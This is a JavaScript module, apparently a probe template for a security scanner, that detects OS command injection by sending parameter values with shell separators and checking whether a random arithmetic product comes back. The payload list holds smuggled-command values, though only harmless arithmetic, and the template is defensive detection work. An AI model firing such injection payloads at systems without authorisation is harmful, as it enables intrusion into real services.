'use strict';

module.exports = {
  id: 'cmd-injection',
  name: 'OS command injection',
  category: 'Injection',
  severity: 'Critical',
  proofVersion: 2,
  description: 'Appends shell separators to a parameter and looks for a unique marker echoed back. A reflected marker is proof the shell parsed the value; the template never runs a destructive command.',
  tags: ['rce', 'command-injection', 'shell'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Endpoint path', default: '/ping', placeholder: '/ping' },
    { name: 'param', label: 'Parameter', default: 'host', placeholder: 'host' },
    { name: 'value', label: 'Base value', default: '127.0.0.1' },
  ],
  async run(ctx) {
      const path = String(ctx.params.path || '/ping');
      const param = String(ctx.params.param || 'host');
      const value = String(ctx.params.value || '127.0.0.1');

      const send = async (payload) => {
        const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(payload)}`;
        return ctx.http(url);
      };

      /* ---- the proof is a COMPUTED value, not an echoed marker -------------
       * An echoed marker cannot prove execution: `echo PING <host>` prints the
       * host, so `?host=127.0.0.1; echo cmdabcd` and `?host=cmdabcd` both return
       * `cmdabcd`. A reflection-only page does the same. The marker is present in
       * the request either way, so its presence in the response says nothing.
       *
       * Arithmetic fixes this. The payload carries two factors; the response must
       * carry their PRODUCT, a string that appears nowhere in the request. Only a
       * shell that evaluated the expression can produce it. */
      const a = 1000 + Math.floor(Math.random() * 8000);
      const b = 1000 + Math.floor(Math.random() * 8000);
      const product = String(a * b);

      /* ---- negative control: the product must not already be on the page ---
       * A page that happens to contain the number (a price, an id, a timestamp)
       * would otherwise read as execution. Baseline first, exactly as the family
       * probes do. */
      const controlRes = await send(value);
      if (!controlRes.ok) { ctx.log(`control request failed: ${controlRes.error}`); return; }
      if (typeof ctx.control === 'function') ctx.control('control:computed-value-absent-from-baseline');
      if (String(controlRes.body || '').includes(product)) {
        ctx.log(`the computed value ${product} is already present in the baseline response; it cannot serve as proof`);
        return;
      }
      ctx.log(`control -> ${controlRes.status}, ${a}*${b}=${product} absent from the baseline`);

      /* Each payload asks the shell to compute the product. The literal request
         text never contains it. */
      const payloads = [
        `${value}; expr ${a} \\* ${b}`,
        `${value} && expr ${a} \\* ${b}`,
        `${value} | expr ${a} \\* ${b}`,
        `${value} $(expr ${a} \\* ${b})`,
        `${value} \`expr ${a} \\* ${b}\``,
        `${value}; echo $(( ${a} * ${b} ))`,
        `${value} $((${a}*${b}))`,
        `${value}%0aexpr ${a} \\* ${b}`,
      ];
      for (const payload of payloads) {
        const res = await send(payload);
        if (!res.ok) { ctx.log(`${payload}: ${res.error}`); continue; }
        const hit = String(res.body || '').includes(product);
        ctx.log(`${payload} → ${res.status} computed=${hit}`);
        if (!hit) continue;
        ctx.finding({
          severity: 'Critical',
          title: `OS command injection in "${param}"`,
          endpoint: res.url,
          param,
          payload,
          confidence: 'confirmed',
          evidence: {
            status: res.status,
            /* The arithmetic is the proof: the product is absent from the request
               and from the baseline, so something evaluated it. */
            computation: { expression: `${a} * ${b}`, result: product, inRequest: false },
            control: {
              payload: value,
              status: controlRes.status,
              productPresent: false,
              meaning: 'the computed value appears only when shell syntax is present',
            },
            sample: String(res.body).slice(0, 500),
          },
        });
        return;
      }
      ctx.log('no payload produced the computed value; the parameter is not shell-evaluated (not a negative for other classes)');
    },
};
